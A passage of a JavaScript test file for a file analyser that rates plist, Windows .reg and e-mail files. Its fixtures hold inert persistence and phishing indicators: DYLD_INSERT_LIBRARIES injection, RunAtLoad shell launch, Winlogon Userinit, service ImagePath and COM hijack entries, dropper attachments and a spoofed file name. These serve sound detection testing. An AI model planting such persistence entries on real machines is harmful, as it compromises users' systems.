  const bad = plist(ctx, B.bplistBadRefs(100_000));
  assert.deepEqual(bad.notes.damage, ['100,000 references name objects past the 2 of its offset table']);
  // A stub is one shared node, and is not text of the file.
  assert.equal(bad.strings, 0);
  assert.equal(run(ctx, `(() => { const r = new PlistRenderer()._parseBinaryPlist(buf, { limits: [], damage: [] }); return new Set(r._items).size; })()`,
    { buf: new Uint8Array(B.bplistBadRefs(1000)) }), 1);
  const top = plist(ctx, B.bplistLaunchAgent(1, 1, { top: 10 }));
  assert.deepEqual(top.notes.damage, ['its top object is number 10, past the 10 objects of its offset table']);
  const none = plist(ctx, B.bplistLaunchAgent(1, 1, { count: 0 }));
  assert.deepEqual(none.notes.damage, ['it holds no objects']);
  // Repeats past the budget are one stub, shared: memory in proportion to
  // the references, never a string each.
  const cut = run(ctx, `(() => { const r = new PlistRenderer()._parseBinaryPlist(buf, { limits: [], damage: [] }); return { kinds: new Set(r._items.filter(x => x._stub)).size, stubs: r._items.filter(x => x._stub).length }; })()`,
    { buf: new Uint8Array(B.bplistCutRepeats(300_000, 100)) });
  assert.equal(cut.kinds, 1);
  assert.ok(cut.stubs > 200_000, `${cut.stubs}`);
});

test('plist: cheap repeats do not spend the budget a launch agent\'s keys need', () => {
  const ctx = plistCtx();
  // 400 repeats of a 100-item array (40,000 nodes, a 7 KB file) before
  // the top dict names the environment again: it is placed, and its
  // DYLD_INSERT_LIBRARIES rates the file.
  const r = run(ctx, `(() => { const p = new PlistRenderer(); const f = p.analyzeForSecurity(buf.buffer, 'a.plist');
    return { risk: f.risk, sig: f.signatureMatches.map(s => s.severity + ' ' + s.label), inc: f.incomplete || [] }; })()`,
  { buf: new Uint8Array(B.bplistRepeatsThenEnv(400, 300)) });
  assert.equal(r.risk, 'critical');
  assert.ok(r.sig.includes('critical DYLD_INSERT_LIBRARIES Injection'), r.sig.join());
  assert.deepEqual(r.inc, []);
});

// The analyser's rows and what it says was not read, the view's
// warnings, and whether the top dict holds a stub (a key or a value).
function plistRated(ctx, bytes) {
  return run(ctx, `(() => { const p = new PlistRenderer(); const f = p.analyzeForSecurity(buf.buffer, 'a.plist');
    const root = p._parseBinaryPlist(buf, { limits: [], damage: [] });
    return { risk: f.risk, sig: f.signatureMatches.map(s => s.severity + ' ' + s.label), meta: f.metadata,
      inc: (f.incomplete || []).map(i => i.severity + ' ' + i.what + ' (' + i.why + ')'),
      warn: p._generateWarnings(root, 'a.plist').map(w => w.sev + ' ' + w.label.split(' — ')[0]),
      stub: root._entries.some(e => e._keyStub || e.value._stub) }; })()`, { buf: new Uint8Array(bytes) });
}

test('plist: what the analyser rates is read from the objects, whatever the repeat budget left in the tree', () => {
  const ctx = plistCtx();
  const REPEAT = /^info the property list was read only in part \(an object named again by reference is listed again each time, until the repeats add 16,777,216 characters of text; \d+ more references? (was|were) not listed\)$/;
  // 1,100 repeats of 16 KiB spend the budget before the top dict names
  // the environment (and the program, its arguments, a key) again: in
  // the tree they are stubs; the analyser reads them all the same.
  const cases = [
    ['env', ['critical DYLD_INSERT_LIBRARIES Injection']],
    ['prog', ['critical RunAtLoad Shell Execution', 'critical DYLD_INSERT_LIBRARIES Injection']],
    ['args', ['critical RunAtLoad Shell Execution', 'critical DYLD_INSERT_LIBRARIES Injection']],
    ['key', ['critical DYLD_INSERT_LIBRARIES Injection']],
  ];
  for (const [kind, sig] of cases) {
    for (const repeats of [1_100, 900]) {
      const r = plistRated(ctx, B.bplistRepeatCut(kind, repeats, 16_384));
      const cut = repeats > 1_024;
      assert.equal(r.stub, cut, `${kind} ${repeats}: a stub in the tree`);
      assert.equal(r.risk, 'critical', `${kind} ${repeats}`);
      for (const x of sig) assert.ok(r.sig.includes(x), `${kind} ${repeats}: ${r.sig.join()}`);
      assert.ok(r.warn.includes('critical DYLD_INSERT_LIBRARIES injection'), `${kind} ${repeats}: ${r.warn.join()}`);
      if (cut) { assert.equal(r.inc.length, 1, r.inc.join()); assert.match(r.inc[0], REPEAT); } else assert.deepEqual(r.inc, []);
      if (kind === 'prog') assert.equal(r.meta.program, '/bin/sh');
      if (kind === 'args') assert.equal(r.meta.programArguments, '/bin/sh -c echo hi');
      assert.equal(r.meta.classification, 'LaunchAgent (user-level persistence)');
    }
  }
});

test('plist: reading the rated values through repeats is bounded apart, and a cut is said', () => {
  const ctx = plistCtx();
  const L = ctx.PARSER_LIMITS;
  assert.equal(L.PLIST_LOOKUP_UNITS, 16 * 1024 * 1024);
  const why = (key) => key + ' is read up to 16,777,216 items and characters, through objects named again; the rest was not read';
  const CUT = (key) => 'medium the value of ' + key + ' was read only in part (' + why(key) + ')';
  // Arguments that name a 16 KiB string 1,100 times: 18 Mi characters,
  // past the bound; what was read of them is at most the bound.
  const args = plistRated(ctx, B.bplistLongArgs(1_100, 16_384));
  assert.deepEqual(args.inc.filter(i => i.startsWith('medium the value of')), [CUT('ProgramArguments')]);
  assert.ok(args.warn.includes('medium Read only in part: ' + why('ProgramArguments')), args.warn.join());
  // Under it, all is read: the arguments end with the shell.
  const fits = plistRated(ctx, B.bplistLongArgs(900, 16_384));
  assert.deepEqual(fits.inc, []);
  assert.ok(fits.sig.includes('critical RunAtLoad Shell Execution'), fits.sig.join());
  // URL types that name one dict 20,000 times, whose schemes name one
  // scheme 20,000 times: 400 million items read through repeats, stopped
  // at the bound, in well under the test's limit.
  const t0 = Date.now();
  const url = plistRated(ctx, B.bplistUrlTypes(20_000, 20_000));
  assert.ok(Date.now() - t0 < 5_000, `${Date.now() - t0} ms`);
  assert.deepEqual(url.inc.filter(i => i.startsWith('medium the value of')), [CUT('CFBundleURLTypes')]);
  assert.ok(url.sig.includes('low URL Scheme Registration'));
});

test('plist: each key looked up has its bound to itself: long arguments leave the environment read', () => {
  const ctx = plistCtx();
  const CUT = 'medium the value of ProgramArguments was read only in part (ProgramArguments is read up to 16,777,216 items and characters, through objects named again; the rest was not read)';
  // Arguments that name one 12 KiB data object 1,024 times (16 Ki
  // characters of Base64 each, 16 Mi in all, past the bound), then an
  // environment that injects a library: the environment is read, in the
  // analyser and in the view's warnings alike.
  for (const refs of [1_024, 1_023]) {
    const r = plistRated(ctx, B.bplistArgsThenEnv(refs, 12_288, 0x69));
    assert.equal(r.risk, 'critical', `${refs}`);
    assert.ok(r.sig.includes('critical DYLD_INSERT_LIBRARIES Injection'), `${refs}: ${r.sig.join()}`);
    assert.ok(r.warn.includes('critical DYLD_INSERT_LIBRARIES injection'), `${refs}: ${r.warn.join()}`);
    const cut = refs === 1_024;
    assert.deepEqual(r.inc, cut ? [CUT] : [], `${refs}`);
    assert.equal(r.warn.some(w => /^medium Read only in part: ProgramArguments /.test(w)), cut, `${refs}: ${r.warn.join()}`);
    assert.ok(!r.warn.some(w => /Read only in part: EnvironmentVariables/.test(w)), r.warn.join());
  }
});

test('plist: a value written into the metadata is cut at 500 characters, its length said; what is rated is not', () => {
  const ctx = plistCtx();
  // 64 references to 12 KiB of zero bytes (Base64 'AAAA…'), then /bin/sh:
  // a megabyte of unbroken text the sidebar would lay out whole.
  const refs = 64, b64 = 16_384;
  const r = plistRated(ctx, B.bplistArgsThenEnv(refs, 12_288, 0));
  const n = refs * (b64 + 1) + '/bin/sh'.length;
  const tail = '\u2026 (' + n.toLocaleString('en-US') + ' characters)';
  assert.equal(r.meta.programArguments.length, 500 + tail.length);
  assert.equal(r.meta.programArguments, 'A'.repeat(500) + tail);
  // The shell after the cut still rates the file, and nothing is said
  // to be unread.
  assert.ok(r.sig.includes('critical RunAtLoad Shell Execution'), r.sig.join());
  assert.equal(r.risk, 'critical');
  assert.deepEqual(r.inc, []);
  // Every value from the file the analyser writes there is cut.
  const o = [null, B.bpAscii('Label'), B.bpAscii('L'.repeat(600)), B.bpAscii('RunAtLoad'), Buffer.from([0x09]),
    B.bpAscii('Program'), B.bpAscii('/bin/sh ' + 'P'.repeat(592))];
  o[0] = B.bpDict([1, 3, 5], [2, 4, 6]);
  const p = plistRated(ctx, B.bplist(o));
  assert.equal(p.meta.label, 'L'.repeat(500) + '\u2026 (600 characters)');
  assert.equal(p.meta.program, '/bin/sh ' + 'P'.repeat(492) + '\u2026 (600 characters)');
  assert.ok(p.sig.includes('critical RunAtLoad Shell Execution'), p.sig.join());
  for (const [k, v] of [['CFBundleIdentifier', 'bundleIdentifier'], ['CFBundleName', 'bundleName'], ['CFBundleExecutable', 'executable']]) {
    const p = plistRated(ctx, B.bplist([B.bpDict([1], [2]), B.bpAscii(k), B.bpAscii('b'.repeat(501))]));
    assert.equal(p.meta[v], 'b'.repeat(500) + '\u2026 (501 characters)', k);
  }
  // At 500 the value is whole.
  const whole = plistRated(ctx, B.bplist([B.bpDict([1], [2]), B.bpAscii('Program'), B.bpAscii('w'.repeat(500))]));
  assert.equal(whole.meta.program, 'w'.repeat(500));
});

test('plist: a key named by many entries is one warning; the view lists the environment and its warnings within its cap', () => {
  const ctx = plistCtx();
  const warn = (bytes) => run(ctx, `(() => { const p = new PlistRenderer(); const root = p._parseBinaryPlist(buf, { limits: [], damage: [] });
    const w = p._generateWarnings(root, 'a.plist'); const f = p.analyzeForSecurity(buf.buffer, 'a.plist');
    return { n: w.length, dyld: w.filter(x => /DYLD/.test(x.label)).map(x => x.sev + ' ' + x.label),
      sig: f.signatureMatches.filter(s => /DYLD/.test(s.label)).map(s => s.label + ' ' + s.count) }; })()`, { buf: new Uint8Array(bytes) });
  // 30,000 entries of one key: one warning for it, one for DYLD_INSERT_LIBRARIES.
  const same = warn(B.bplistEnv(30_000, 'DYLD_X'));
  assert.equal(same.dyld.length, 2);
  assert.deepEqual(same.dyld, ['high DYLD environment variable: DYLD_X — potential library hijacking',
    'critical DYLD_INSERT_LIBRARIES injection — loads malicious dylib into all processes']);
  assert.equal(same.sig.length, 1);
  assert.deepEqual(same.sig, ['DYLD_INSERT_LIBRARIES Injection 1']);
  // 30,000 keys: 1,000 warnings, then one that says how many more.
  const keys = warn(B.bplistEnv(30_000, 'DYLD_X', true));
  assert.equal(keys.dyld.length, ctx.PlistRenderer.ENV_LISTED + 2);
  assert.ok(keys.dyld.includes('high … 29,000 more DYLD environment variables (the list shows 1,000)'), keys.dyld.slice(-3).join());
  assert.ok(keys.dyld.includes('critical DYLD_INSERT_LIBRARIES injection — loads malicious dylib into all processes'));
  // The analyser rates the key once, however many entries name it.
  const twice = warn(B.bplistEnv(3, 'DYLD_INSERT_LIBRARIES'));
  assert.equal(twice.sig.length, 1);
  assert.deepEqual(twice.sig, ['DYLD_INSERT_LIBRARIES Injection 4']);
});

// ── .reg ─────────────────────────────────────────────────────────────────────

const regCtx = () => loadModules(['src/constants.js', 'src/renderers/reg-renderer.js'],
  { expose: ['RegRenderer', 'PARSER_LIMITS', 'IOC', 'lfNormalize'] });

function regAnalyse(ctx, bytes) {
  return run(ctx, `(() => {
    const r = new RegRenderer();
    const f = r.analyzeForSecurity(buf.buffer.slice(buf.byteOffset, buf.byteOffset + buf.byteLength), 'x.reg');
    const text = lfNormalize(r._decodeText(buf));
    const rows = (f.interestingStrings || []).concat(f.externalRefs || []);
    return {
      risk: f.risk, incomplete: f.incomplete || [],
      counts: (f.externalRefs.find(x => /registry key\\(s\\)/.test(x.url)) || {}).url,
      rows: rows.length,
      located: (f.interestingStrings || []).map(x => ({ type: x.type, url: x.url, at: x._sourceOffset === undefined ? null : text.substr(x._sourceOffset, x._sourceLength) })),
    };
  })()`, { buf: new Uint8Array(bytes) });
}

test('reg: a hundred thousand keys are read in linear time; 2,000 listed, the rest counted and said', () => {
  const ctx = regCtx();
  const t0 = Date.now();
  const r = regAnalyse(ctx, B.regKeys(100_000));
  const ms = Date.now() - t0;
  assert.ok(ms < LIMIT_MS, `${ms} ms`);
  assert.equal(r.counts, '100000 registry key(s), 100000 value(s), 0 deletion(s)');
  assert.equal(r.located.filter(x => x.type === 'Registry Key').length, ctx.PARSER_LIMITS.REG_MAX_LISTED);
  assert.equal(r.incomplete.length, 1);
  assert.equal(r.incomplete[0].severity, 'info');
  assert.match(r.incomplete[0].why, /98,000 more keys not listed \(the listing stops at 2,000\); 98,000 more values not listed/);
});

test('reg: each indicator\'s place is its own line, in the text the view shows (CRLF, UTF-16, continued lines)', () => {
  const ctx = regCtx();
  const text = [
    'Windows Registry Editor Version 5.00',
    '; HKEY_CURRENT_USER\\Software\\Run\\Later and C:\\\\Tools\\\\a.exe mentioned first in a comment',
    '',
    '[HKEY_CURRENT_USER\\Software\\Run\\Later\\Sub]',
    '[HKEY_CURRENT_USER\\Software\\Run\\Later]',
    '"__proto__"="C:\\\\Tools\\\\a.exe"',
    '"constructor"="\\\\\\\\host.example.invalid\\\\share\\\\b.dll"',
    '"hasOwnProperty"=hex(2):43,00,3a,00,\\',
    '  5c,00,00,00',
    '"Long"="C:\\\\Program Files\\\\x\\\\y.exe \\',
    '  --flag"',
    '@="rundll32.exe c.dll,Entry"',
    '',
  ];
  for (const nl of ['\r\n', '\n', '\r\n\r']) {
    for (const utf16 of [false, true]) {
      const r = regAnalyse(ctx, B.regText(text.join(nl), utf16));
      const where = new Map(r.located.map(x => [x.type + ' ' + x.url, x.at]));
      // The reader's own indicators. pushIOC adds the server of a UNC
      // path beside it (emitUncHost) with no place of its own.
      for (const x of r.located) {
        if (x.type === 'Hostname' && x.url === 'host.example.invalid') continue;
        const k = `${x.type} ${x.url} (${JSON.stringify(nl)}, utf16 ${utf16})`;
        assert.ok(x.at !== null, `${k}: no place`);
        assert.ok(x.at === x.url || x.at === x.url.replace(/\\/g, '\\\\'), `${k}: ${JSON.stringify(x.at)}`);
      }
      assert.ok(where.has('Registry Key HKEY_CURRENT_USER\\Software\\Run\\Later'));
      assert.ok(where.has('File Path C:\\Tools\\a.exe'));
      assert.ok(where.has('UNC Path \\\\host.example.invalid\\share\\b.dll'));
      assert.ok(where.has('Hostname host.example.invalid'));
      assert.ok(where.has('Process rundll32.exe'));
    }
  }
  // Prototype names as value names did not reach Object.prototype.
  assert.equal(run(ctx, `(${PROTO_CLEAN_SRC})()`), true);
});

test('reg: hostile lines (a key with no end, a continuation a hundred thousand lines long, a megabyte value)', () => {
  const ctx = regCtx();
  const cases = [
    'Windows Registry Editor Version 5.00\r\n' + '[HKEY_CURRENT_USER\\'.repeat(100_000),
    'Windows Registry Editor Version 5.00\r\n[HKEY_CURRENT_USER\\A]\r\n"v"=hex:' + '00,\\\r\n'.repeat(100_000) + '00\r\n',
    'Windows Registry Editor Version 5.00\r\n[HKEY_CURRENT_USER\\A]\r\n"v"="' + 'C:\\\\'.repeat(250_000) + '"\r\n',
    'Windows Registry Editor Version 5.00\r\n' + '[HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\s]\r\n"ImagePath"="cmd.exe /c x"\r\n'.repeat(30_000),
  ];
  for (const c of cases) {
    const t0 = Date.now();
    regAnalyse(ctx, Buffer.from(c, 'utf8'));
    assert.ok(Date.now() - t0 < LIMIT_MS);
  }
  // Thirty thousand copies of one suspicious key and value: one warning
  // each (they are told apart before the cap), the keys counted, said.
  const r = regAnalyse(ctx, Buffer.from(cases[3], 'utf8'));
  assert.equal(r.risk, 'critical');
  assert.match(r.incomplete.map(x => x.why).join(), /^28,000 more keys not listed \(the listing stops at 2,000\); 28,000 more values not listed/);
});

test('reg: an indicator is placed in the data it came from, never in the value\'s name', () => {
  const ctx = regCtx();
  const text = ['Windows Registry Editor Version 5.00', '', '[HKEY_CURRENT_USER\\Software\\Example\\Key]',
    '"C:\\\\Users\\\\Public\\\\a.exe"="C:\\\\Users\\\\Public\\\\a.exe"',
    '"b.exe"="C:\\\\Tools\\\\b.exe"',
    '"\\\\\\\\h.example.invalid\\\\s"="\\\\\\\\h.example.invalid\\\\s"',
    '"x"=hex(2):43,00,\\', '  3a,00', '"c.exe \\', 'tail"="c:\\\\x\\\\c.exe"', ''];
  for (const nl of ['\r\n', '\n']) {
    const raw = text.join(nl);
    const r = regAnalyse(ctx, Buffer.from(raw, 'utf8'));
    const norm = raw.replace(/\r\n/g, '\n');
    for (const x of r.located) {
      if (x.type === 'Registry Key' || (x.type === 'Hostname' && x.url === 'h.example.invalid')) continue;
      const k = `${x.type} ${x.url} (${JSON.stringify(nl)})`;
      assert.ok(x.at !== null, `${k}: no place`);
      // The place is after the line's '"=': in the data.
      const where = run(ctx, `(() => { const r = new RegRenderer(); const f = r.analyzeForSecurity(buf.buffer.slice(buf.byteOffset, buf.byteOffset + buf.byteLength), 'x.reg');
        return f.interestingStrings.filter(s => s.type === t && s.url === u).map(s => s._sourceOffset); })()`,
        { buf: new Uint8Array(Buffer.from(raw, 'utf8')), t: x.type, u: x.url });
      const lineStart = norm.lastIndexOf('\n', where[0]) + 1;
      const eq = norm.indexOf('"=', lineStart);
      assert.ok(where[0] > eq, `${k}: placed at ${where[0]}, in the name (data from ${eq + 2})`);
    }
    assert.ok(r.located.some(x => x.type === 'Process' && x.url === 'a.exe'));
    assert.ok(r.located.some(x => x.type === 'Process' && x.url === 'b.exe'));
  }
});

test('reg: warnings are told apart before the cap, the most severe kept, and the cap never lowers the tier', () => {
  const ctx = regCtx();
  const HDR = 'Windows Registry Editor Version 5.00\r\n\r\n';
  const highs = ['[HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon]\r\n"Userinit"="C:\\\\Windows\\\\system32\\\\userinit.exe,C:\\\\Users\\\\Public\\\\upd.exe"\r\n',
    '[HKEY_CURRENT_USER\\Software\\Classes\\CLSID\\{00000000-1111-2222-3333-444444444444}\\InprocServer32]\r\n@="C:\\\\Users\\\\Public\\\\x.dll"\r\n'].join('');
  // 3,000 copies of one suspicious key, then two more high warnings.
  const same = regAnalyse(ctx, Buffer.from(HDR + '[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\P]\r\n'.repeat(3000) + highs, 'utf8'));
  const sameRows = run(ctx, `(() => new RegRenderer()._analyze(new RegRenderer()._decodeText(buf)).warnings.map(w => w.sev + ' ' + w.label))()`,
    { buf: new Uint8Array(Buffer.from(HDR + '[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\P]\r\n'.repeat(3000) + highs, 'utf8')) });
  assert.equal(sameRows.filter(w => /^high Suspicious/.test(w)).length, 4, sameRows.join('\n'));
  assert.equal(same.risk, 'critical');
  // 2,500 distinct medium deletions, then the high ones: the highs are
  // kept, mediums give way, and what was not listed is said.
  const del = HDR + Array.from({ length: 2500 }, (_, i) => `[-HKEY_CURRENT_USER\\Software\\Pad\\k${i}]\r\n`).join('') + highs;
  const rows = run(ctx, `(() => new RegRenderer()._analyze(new RegRenderer()._decodeText(buf)).warnings.map(w => w.sev + ' ' + w.label))()`,
    { buf: new Uint8Array(Buffer.from(del, 'utf8')) });
  assert.equal(rows.filter(w => /^high Suspicious (registry key|value)/.test(w)).length, 3, rows.filter(w => /^high/.test(w)).join('\n'));
  const d = regAnalyse(ctx, Buffer.from(del, 'utf8'));
  assert.equal(d.risk, 'critical');
  assert.match(d.incomplete.map(x => x.why).join(), /503 more warnings about single keys or values not listed \(the list stops at 2,000, the most severe kept\)/);
});

// ── E-mail ───────────────────────────────────────────────────────────────────

const emlCtx = (shims) => loadModules(['src/constants.js', 'src/renderer-helpers.js', 'src/inner-files.js', 'src/renderers/eml-renderer.js'],
  { expose: ['EmlRenderer', 'PARSER_LIMITS'], shims });

// `deadline`: the walk's clock (EML_WALK_MS from now when not given).
function emlParse(ctx, bytes, deadline) {
  return run(ctx, `(() => {
    const e = new EmlRenderer()._parse(new TextDecoder().decode(buf), deadline);
    const c = e.checked;
    return { read: e.read, names: e.attachments.map(a => a.filename), sizes: e.attachments.map(a => a.size),
      files: EmlRenderer.innerFiles(e.attachments, a => a.filename).map(x => x.name),
      checked: { bidi: c.bidi, danger: c.danger, tnef: c.tnef, qr: c.qr.map(q => q.filename) },
      html: e.bodyHtml, text: e.bodyText,
      limits: EmlRenderer.readLimits(e).map(l => l.severity + ' ' + l.what + ': ' + l.text), unterminated: !!e.unterminated };
  })()`, { buf: new Uint8Array(bytes), deadline });
}

// The analyser's rows: tier, attachment rows, TNEF rows, what it says was
// not read.
function emlAnalyse(ctx, bytes) {
  return vm.runInContext(`(async () => { const f = await new EmlRenderer().analyzeForSecurity(buf.buffer);
    return JSON.stringify({ risk: f.risk,
      att: f.externalRefs.filter(r => r.type === IOC.ATTACHMENT).map(r => r.url + (r.note ? ' (' + r.note + ')' : '')),
      tnef: f.externalRefs.filter(r => /^TNEF container/.test(r.url)).map(r => r.url + (r.note ? ' (' + r.note + ')' : '')),
      files: (f._innerFiles || []).map(x => x.name),
      incomplete: (f.incomplete || []).map(i => i.severity + ' ' + i.what + ' (' + i.why + ')') }); })()`,
  Object.assign(ctx, { buf: new Uint8Array(bytes), IOC: vm.runInContext('IOC', ctx) }), { timeout: LIMIT_MS }).then(JSON.parse);
}

const ZIP = fs.readFileSync(path.join(REPO, 'examples/archives/ps-dropper.zip'));

test('eml: attachments with no bytes never push out one that holds bytes', async () => {
  const ctx = emlCtx();
  for (const blank of [true, false]) {
    // 2,000 (and 5,000) attachments with no bytes, then a ZIP: the ZIP is
    // a file inside, as on main.
    for (const n of [2_000, 5_000]) {
      const r = emlParse(ctx, B.emlEmptyThen(n, [B.emlAtt('photos.zip', ZIP)], blank));
      assert.deepEqual(r.files, ['photos.zip'], `${n} ${blank}`);
      assert.equal(r.read.kept, 1);
      assert.equal(r.read.listedEmpty, 2_000);
      assert.equal(r.read.emptyNotListed, n - 2_000);
      if (n > 2_000) assert.deepEqual(r.limits, [`info the attachments with no bytes were listed only in part: attachments with no bytes are listed up to 2,000; ${(n - 2_000).toLocaleString('en-US')} more were not listed, but each was checked by its name`]);
      else assert.deepEqual(r.limits, []);
    }
  }
  // Past them, a program is listed and rated as one, with no note.
  const a = await emlAnalyse(ctx, B.emlEmptyThen(3_000, [B.emlAtt('update.exe', 'MZ')], false));
  assert.equal(a.risk, 'high');
  assert.deepEqual(a.att, ['update.exe']);
  assert.deepEqual(a.files, ['update.exe']);
});

test('eml: every attachment the walk visits is checked, listed or not: its name, a winmail.dat\'s names inside', async () => {
  const ctx = emlCtx();
  // 2,000 attachments that hold bytes, then a program and a winmail.dat
  // that names one: neither is listed, both rate the message.
  const bytes = B.emlTextAttsThen(2_000, [B.emlAtt('update.exe', 'MZ'), B.emlAtt('winmail.dat', B.tnefNaming('payload.exe'), 'application/ms-tnef')]);
  const r = emlParse(ctx, bytes);
  assert.equal(r.names.length, 2_000);
  assert.equal(r.read.notListed, 2);
  assert.deepEqual(r.checked.danger, [{ filename: 'update.exe', listed: false }]);
  assert.deepEqual(r.checked.tnef, [{ filename: 'winmail.dat', names: ['payload.exe'], listed: false }]);
  const a = await emlAnalyse(ctx, bytes);
  assert.equal(a.risk, 'high');
  assert.deepEqual(a.att, ['update.exe (Not listed or analysed (past the attachments listed); rated by its name)']);
  assert.deepEqual(a.tnef, ['TNEF container (winmail.dat) — heuristic inner attachment names: payload.exe (Not listed or analysed (past the attachments listed); its inner names read)']);
  assert.deepEqual(a.incomplete, ['info the attachments were listed only in part (attachments that hold bytes are listed up to 2,000; 2 more were not listed or analysed, but each was checked as a listed one is (its name; a winmail.dat, the names inside it))']);
  // Text that reverses its direction, past the cap.
  const bidi = emlParse(ctx, B.emlTextAttsThen(2_000, [B.emlAtt('invoice\u202Efdp.txt', 'x')]));
  assert.deepEqual(bidi.checked.bidi.map(x => x.listed), [false]);
  // A winmail.dat behind 2,000 attachments with no bytes is listed.
  const t = await emlAnalyse(ctx, B.emlEmptyThen(2_000, [B.emlAtt('winmail.dat', B.tnefNaming('payload.exe'), 'application/ms-tnef')]));
  assert.equal(t.risk, 'medium');
  assert.deepEqual(t.tnef, ['TNEF container (winmail.dat) — heuristic inner attachment names: payload.exe']);
});

test('eml: rows about attachments stop at EML_MAX_MEMBERS of each kind; the tier holds', async () => {
  const ctx = emlCtx();
  // 5,000 scripts: 2,000 listed, each with its row; the rest counted.
  const many = await emlAnalyse(ctx, B.emlAttachments(5_000));
  assert.equal(many.risk, 'high');
  assert.equal(many.att.length, 2_000);
  assert.match(many.incomplete.join(), /3,000 more attachments rate the message the same way without a row of its own/);
  const r = emlParse(ctx, B.emlAttachments(100_000));
  assert.equal(r.names.length, 2_000);
  assert.equal(r.read.notListed, 98_000);
  assert.equal(r.read.unrowed, 98_000);
});

test('eml: every part is read, however many come first: a body, a ZIP, a forwarded message', async () => {
  const ctx = emlCtx();
  const html = 'Content-Type: text/html\r\n\r\n<html><body><a href="https://login.example.invalid/verify">Verify</a></body></html>\r\n';
  const r = emlParse(ctx, B.emlBlankPartsThen(10_000, [html, B.emlAtt('photos.zip', ZIP)]));
  assert.match(r.html, /login\.example\.invalid/);
  assert.deepEqual(r.files, ['photos.zip']);
  assert.deepEqual(r.limits, []);
  // A forwarded message (its own boundary) holding a program: kept as a
  // file inside, which the contents scan opens.
  const fwd = 'Content-Type: message/rfc822\r\n\r\n' + B.emlParts([B.emlAtt('update.exe', 'MZ')]).toString('latin1').replace(/"B"/, '"C"').replace(/--B/g, '--C') + '\r\n';
  const f = emlParse(ctx, B.emlBlankPartsThen(100_000, [fwd]));
  assert.deepEqual(f.names, ['inline-content']);
  const a = await emlAnalyse(ctx, B.emlBlankPartsThen(10_000, [html], 'Reply-To: x@example.net\r\n'));
  assert.equal(a.risk, 'high');
});

test('eml: nesting is followed as deep as it goes, however large the parts, within the walk\'s clock', () => {
  const ctx = emlCtx();
  const leaf = 'Content-Type: application/octet-stream; name="deep.ps1"\r\nContent-Disposition: attachment; filename="deep.ps1"\r\n\r\nWrite-Host deep\r\n';
  for (const depth of [31, 33, 40, 500, 2_000]) {
    const r = emlParse(ctx, B.emlMimeDepthClean(depth, leaf));
    assert.deepEqual(r.names, ['deep.ps1'], `${depth}`);
    assert.deepEqual(r.limits, [], `${depth}`);
  }
  // 1 MB at the bottom of 200 levels: each level scans it again, 200
  // million characters of cheap text in all; no count stops it.
  const big = emlParse(ctx, B.emlNestedLarge(200, 1_000_000, leaf));
  assert.deepEqual(big.names, ['deep.ps1']);
  assert.deepEqual(big.limits, []);
});

test('eml: the walk stops at its clock, before a body or a part, and says how many parts were not read', async () => {
  const { clock, shims } = fakeClock();
  const ctx = emlCtx(shims);
  assert.equal(ctx.PARSER_LIMITS.EML_WALK_MS, 2_000);
  const leaf = 'Content-Type: application/octet-stream; name="deep.ps1"\r\nContent-Disposition: attachment; filename="deep.ps1"\r\n\r\nWrite-Host deep\r\n';
  // A deadline already past: the top body is not opened.
  const past = emlParse(ctx, B.emlMimeDepthClean(5, leaf), 1);
  assert.deepEqual(past.names, []);
  assert.deepEqual([past.read.late, past.read.notRead], [true, 1]);
  assert.deepEqual(past.limits, ['medium the message was read only in part: the MIME walk ran out of time: the walk reads for 2 s at the most (each level of nesting scans its part again); 1 part at the levels it had reached was not read']);
  // Each read of the clock moves it 1 ms. Ten attachments: a deadline 4
  // ms on reads the body (1) and three parts (2 to 4); the other seven
  // are counted.
  clock.step = 1;
  const parts = Array.from({ length: 10 }, (_, i) => B.emlAtt(`f${i}.txt`, 'x'));
  const flat = emlParse(ctx, B.emlParts(parts), clock.t + 4);
  assert.deepEqual(flat.names, ['f0.txt', 'f1.txt', 'f2.txt']);
  assert.deepEqual([flat.read.late, flat.read.notRead], [true, 7]);
  // Nested: each level is a body (1 read) and its one part (1 read); a
  // deadline 6 ms on reads three levels and does not open the fourth's
  // body, which counts as a part not read (the levels above it hold no
  // other part).
  const nested = emlParse(ctx, B.emlMimeDepthClean(10, leaf), clock.t + 6);
  assert.deepEqual(nested.names, []);
  assert.deepEqual([nested.read.late, nested.read.notRead], [true, 1]);
  // The analyser's clock is EML_WALK_MS from when it starts: a clock that
  // moves a second a read stops the walk at its second look.
  clock.step = 1_000;
  const said = await vm.runInContext(`(async () => { const f = await new EmlRenderer().analyzeForSecurity(buf.buffer);
    return JSON.stringify((f.incomplete || []).map(i => i.severity + ' ' + i.what + ' (' + i.why + ')')); })()`,
  Object.assign(ctx, { buf: new Uint8Array(B.emlParts(parts)) }), { timeout: LIMIT_MS });
  clock.step = 0;
  assert.deepEqual(JSON.parse(said), ['medium the message was read only in part: the MIME walk ran out of time (the walk reads for 2 s at the most (each level of nesting scans its part again); 9 parts at the levels it had reached were not read)']);
});

test('eml: attachments are kept within INNER_MAX_BYTES decoded; past it listed, not decoded', () => {
  const ctx = emlCtx();
  const r = run(ctx, `(() => {
    const e = new EmlRenderer();
    const read = { decoded: PARSER_LIMITS.INNER_MAX_BYTES - 10, notDecoded: 0 };
    const a = e._decodeWithin('QUJDREVGRw==', 'base64', read);   // 7 bytes: fits
    const b = e._decodeWithin('QUJDREVGRw==', 'base64', read);   // 7 more: does not
    read.decoded = PARSER_LIMITS.INNER_MAX_BYTES;
    const c = e._decodeWithin('x', '', read);
    return { a: a && a.length, b, c, read, limits: EmlRenderer.readLimits({ read }) };
  })()`);
  assert.equal(r.a, 7);
  assert.equal(r.b, null);
  assert.equal(r.c, null);
  assert.equal(r.read.notDecoded, 2);
  assert.deepEqual(r.limits.map(l => l.severity + ' ' + l.text), ['info attachments are decoded up to 192 MiB in all; 2 more are listed but not decoded']);
});

test('eml: a body is empty as its decode is: blanks in Base64, soft breaks in quoted-printable, nothing in 8-bit', () => {
  const ctx = emlCtx();
  const cases = [['', ''], ['\n', ''], [' \n\t', 'base64'], ['\n', 'base64'], ['=\n=\n', 'quoted-printable'], ['', 'quoted-printable'],
    ['QQ==', 'base64'], ['=41', 'quoted-printable'], ['= \n', 'quoted-printable'], ['!!', 'base64'], ['x', '7bit']];
  for (const [body, cte] of cases) {
